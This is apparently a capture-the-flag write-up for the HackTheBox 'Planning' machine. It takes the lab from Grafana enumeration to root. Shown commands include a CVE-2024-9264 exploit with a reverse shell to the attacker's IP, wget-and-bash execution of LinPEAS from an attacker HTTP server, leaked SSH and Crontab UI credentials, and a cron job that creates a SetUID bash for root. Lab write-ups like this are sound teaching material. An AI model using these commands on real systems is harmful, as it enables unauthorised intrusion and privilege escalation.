# <div align="center">[Planning - HackTheBox writeup](https://www.hackthebox.com/machines/planning)</div>

<div align="center">An Easy Linux machine where I exploit an outdated Grafana for RCE, escape the container with leaked SSH credentials, and escalate to root by abusing a root owned Crontab UI.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Planning" width="500" /></p>

## Introduction

**Planning** is an Easy Linux machine on HackTheBox that covers key penetration testing techniques such as **Grafana exploitation, container escape, and privilege escalation through Crontab UI**. This machine is great for beginners looking to strengthen their enumeration and privilege escalation skills.

## Reconnaissance

After assigning the target IP, I started with an **Nmap scan** to identify open ports and running services:

```
nmap -sV -sC -A 10.10.11.68
```

The scan revealed the following:

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.11 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
| http-title: Grafana
|_Requested resource was /login
```

- **Port 22 (SSH)** running OpenSSH 9.6p1 on Ubuntu
- **Port 80 (HTTP)** running Nginx 1.24.0
- The HTTP service appeared to be hosting a **Grafana login page** (`/login`)

Since the web service was tied to a hostname, I updated my `/etc/hosts` file to include the domain:

```
echo "10.10.11.68 planning.htb" | sudo tee -a /etc/hosts
```

## Enumeration

To uncover additional services, I ran a **vhost scan** against `planning.htb` using Gobuster:

```
gobuster vhost -u http://planning.htb \
-w wordlists/seclists/current/Discovery/DNS/combined_subdomains.txt \
--append-domain -t 50
```

The scan discovered a subdomain:

<p align="center"><img src="images/02-vhost-subdomain.png" alt="Gobuster vhost scan discovering the grafana subdomain" /></p>

This confirmed that the Grafana service was indeed running. I added it to my `/etc/hosts` file:

```
echo "10.10.11.68 grafana.planning.htb" | sudo tee -a /etc/hosts
```

When visiting `http://grafana.planning.htb`, I found a **Grafana login panel**. Credentials were provided for the lab:

- **Username:** `admin`
- **Password:** `0D5oT70Fq13EvB5r`

I logged in successfully and noted that the instance was running an **outdated Grafana version** vulnerable to **CVE-2024-9264**.

<p align="center"><img src="images/03-grafana-version.png" alt="Outdated Grafana version banner" /></p>

<p align="center"><img src="images/04-grafana-panel.png" alt="Grafana panel after login" /></p>

## CVE-2024-9264 (Grafana Authenticated RCE)

This vulnerability allows authenticated users to achieve **remote code execution (RCE)**. I leveraged the public proof-of-concept exploit from nollium's GitHub repository:

```
python3 CVE-2024-9264.py -u admin -p 0D5oT70Fq13EvB5r \
-c "cat /etc/passwd" http://grafana.planning.htb/
```

The exploit executed successfully and confirmed code execution by dumping `/etc/passwd`:

I then verified my privilege level:

```
python3 CVE-2024-9264.py -u admin -p 0D5oT70Fq13EvB5r \
-c "whoami" http://grafana.planning.htb/
```

**Output**:

```
root
```

Dropped into `/usr/share/grafana`, I automated Linux enumeration and privilege escalation checks by running LinPEAS against the Grafana environment.

## Initial Foothold

After some trial and error, and following hints from the HTB Discord community, I discovered an alternative exploit that provided better control over the container environment.

To gain a more stable shell, I cloned the repository and executed the exploit. First, I started a **Netcat listener** on port `4444`:

```
nc -lnvp 4444
```

Then, I triggered the exploit, specifying my VPN IP and the listener port for a reverse shell:

```
python3 poc.py --url http://grafana.planning.htb \
--username admin --password 0D5oT70Fq13EvB5r \
--reverse-ip <your-vpn-ip> --reverse-port 4444
```

And boom !! I received a shell back as **root inside the container**:

```
death@esther:~$ nc -lnvp 4444
Listening on 0.0.0.0 4444
Connection received on 10.10.11.68 48480
sh: 0: can't access tty; job control turned off
#
```

After gaining initial access, I discovered the shell was confined to a Docker container, so I pivoted to researching and exploiting a container escape to reach the host.

## Container Evasion

I noticed that I was dropped inside the `/usr/share/grafana` directory. Rather than manually digging around, I decided to automate the enumeration process by running **LinPEAS**, a popular privilege escalation script.

On my local machine, I hosted the script using a Python HTTP server:

```
python3 -m http.server 8000
```

Then, inside the container, I downloaded and executed it:

```
wget http://10.10.14.62:8000/linpeas.sh && bash linpeas.sh
```

Within seconds, _LinPEAS_ highlighted an interesting discovery "sensitive credentials" stored in **environment variables**:

<p align="center"><img src="images/05-linpeas-env-creds.png" alt="LinPEAS highlighting sensitive credentials in environment variables" /></p>

This revealed valid **SSH credentials**:

- **Username:** `enzo`
- **Password:** `RioTecRANDEntANT!`

With these credentials, I am prepared to log in to the main host via **SSH access**.

## User Flag

Using the recovered credentials, I was able to successfully SSH into the main host as `enzo`:

```
ssh enzo@planning.htb
# password: RioTecRANDEntANT!
```

Once inside, I navigated to the user's home directory and retrieved the **user flag**:

<p align="center"><img src="images/06-user-flag.png" alt="User flag retrieved" /></p>

```
enzo@planning:~$ cat user.txt
```

## Privilege Escalation

With SSH access as `enzo`, I wanted to identify potential privilege escalation vectors. Since I still had my Python HTTP server running, I downloaded and executed **LinPEAS** directly on the host:

```
cd /dev/shm && wget http://10.10.14.62:8000/linpeas.sh && bash linpeas.sh
```

Within seconds, LinPEAS flagged a **suspicious cron configuration file** at `/opt/crontabs/crontab.db`:

<p align="center"><img src="images/07-crontab-db.png" alt="LinPEAS flagging the crontab.db file" /></p>

```
enzo@planning:/dev/shm$ cat /opt/crontabs/crontab.db
{"name":"Grafana backup","command":"/usr/bin/docker save root_grafana -o /var/backups/grafana.tar && /usr/bin/gzip /var/backups/grafana.tar && zip -P P4ssw0rdS0pRi0T3c /var/backups/grafana.tar.gz.zip /var/backups/grafana.tar.gz && rm /var/backups/grafana.tar.gz","schedule":"@daily","stopped":false,"timestamp":"Fri Feb 28 2025 20:36:23 GMT+0000 (Coordinated Universal Time)","logging":"false","mailing":{},"created":1740774983276,"saved":false,"_id":"GTI22PpoJNtRKg0W"}
{"name":"Cleanup","command":"/root/scripts/cleanup.sh","schedule":"* * * * *","stopped":false,"timestamp":"Sat Mar 01 2025 17:15:09 GMT+0000 (Coordinated Universal Time)","logging":"false","mailing":{},"created":1740849309992,"saved":false,"_id":"gNIRXh1WIc9K7BYX"}
```

This revealed **two scheduled jobs**:

1. **Grafana Backup Job (daily):**

- Archives a Docker image named `root_grafana`
- Compresses and zips it with password `P4ssw0rdS0pRi0T3c`
- Could allow **Docker image tampering or extraction**

**2. Cleanup Job (every minute):**

- Executes `/root/scripts/cleanup.sh`
- Running as root is a prime target for privilege escalation if the script or its dependencies are writable.

## Abusing Crontab UI

### Local Service Enumeration

To escalate further, I enumerated local services by running:

```
netstat -tupln
```

The output revealed multiple services bound only to `127.0.0.1`. Among them was a web service listening on **port 8000**:

```
tcp   127.0.0.1:8000   0.0.0.0:*   LISTEN   -
```

Since it wasn't externally accessible, I created an SSH tunnel to forward the service to my attacker machine:

```
ssh enzo@planning.htb -L 8000:127.0.0.1:8000
```

This allowed me to interact with the hidden service locally at `http://127.0.0.1:8000`.

## Crontab UI Exploitation

During enumeration, I discovered `/opt/crontabs/crontab.db`, which contained hardcoded credentials:

- **Username:** `root`
- **Password:** `P4ssw0rdS0pRi0T3c`

When I visited the forwarded service, I was greeted with a **Crontab UI login page**. Using the credentials above, I successfully logged in as `root`.

<p align="center"><img src="images/08-crontab-ui-login.png" alt="Crontab UI login page" /></p>

## Gaining Root via Crontab UI

After accessing the Crontab web UI as **root**, I reviewed existing jobs and confirmed I could create new cron entries a clear **privilege escalation** and **persistence** vector via scheduled tasks.

To exploit this, I created a new job named **test** and used the following payload:

1. **Click** on **New**

<p align="center"><img src="images/09-click-new.png" alt="Clicking New in Crontab UI" /></p>

**2. Give it a name** to `test`

**3. Command** to

```
cp /bin/bash /tmp/bash && chmod u+s /tmp/bash
```

- `cp /bin/bash /tmp/bash`: Copies the system's Bash binary into `/tmp`.
- `chmod u+s /tmp/bash`: Applies the **SetUID** bit, ensuring that anyone who runs `/tmp/bash` executes it with **root privileges**.

<p align="center"><img src="images/10-command.png" alt="Setting the command for the cron job" /></p>

**4. Set minute** to `1`

**5. Click on Set**

<p align="center"><img src="images/11-set-minute.png" alt="Setting the minute for the cron job" /></p>

**6. Click on Save**

<p align="center"><img src="images/12-save.png" alt="Saving the cron job" /></p>

## Execution and Verification

Instead of waiting for the cron job to execute on schedule, I simply clicked on **Run Now** in the Crontab UI.

<p align="center"><img src="images/13-run-now.png" alt="Clicking Run Now in Crontab UI" /></p>

Then, I checked the `/tmp` directory:

```
ls /tmp
```

Among various systemd temp files, I found the newly created binary **bash**. Its permissions confirmed that the SetUID bit was successfully applied.

<p align="center"><img src="images/14-tmp-bash-perms.png" alt="SetUID bash binary in /tmp" /></p>

## Getting Root Shell

Finally, I executed the following command to gain a root shell:

```
/tmp/bash -p
```

The `-p` flag ensures that the privileged UID is preserved. The shell prompt changed, and running:

## Root Flag

With full system compromise achieved, I navigated to the root directory and read the final flag:

<p align="center"><img src="images/15-root-flag-1.png" alt="Root flag" /></p>

<p align="center"><img src="images/16-root-flag-2.png" alt="Root shell and flag" /></p>

> Thanks for reading, and I hope this write-up helps others sharpening their penetration testing and privilege escalation skills.
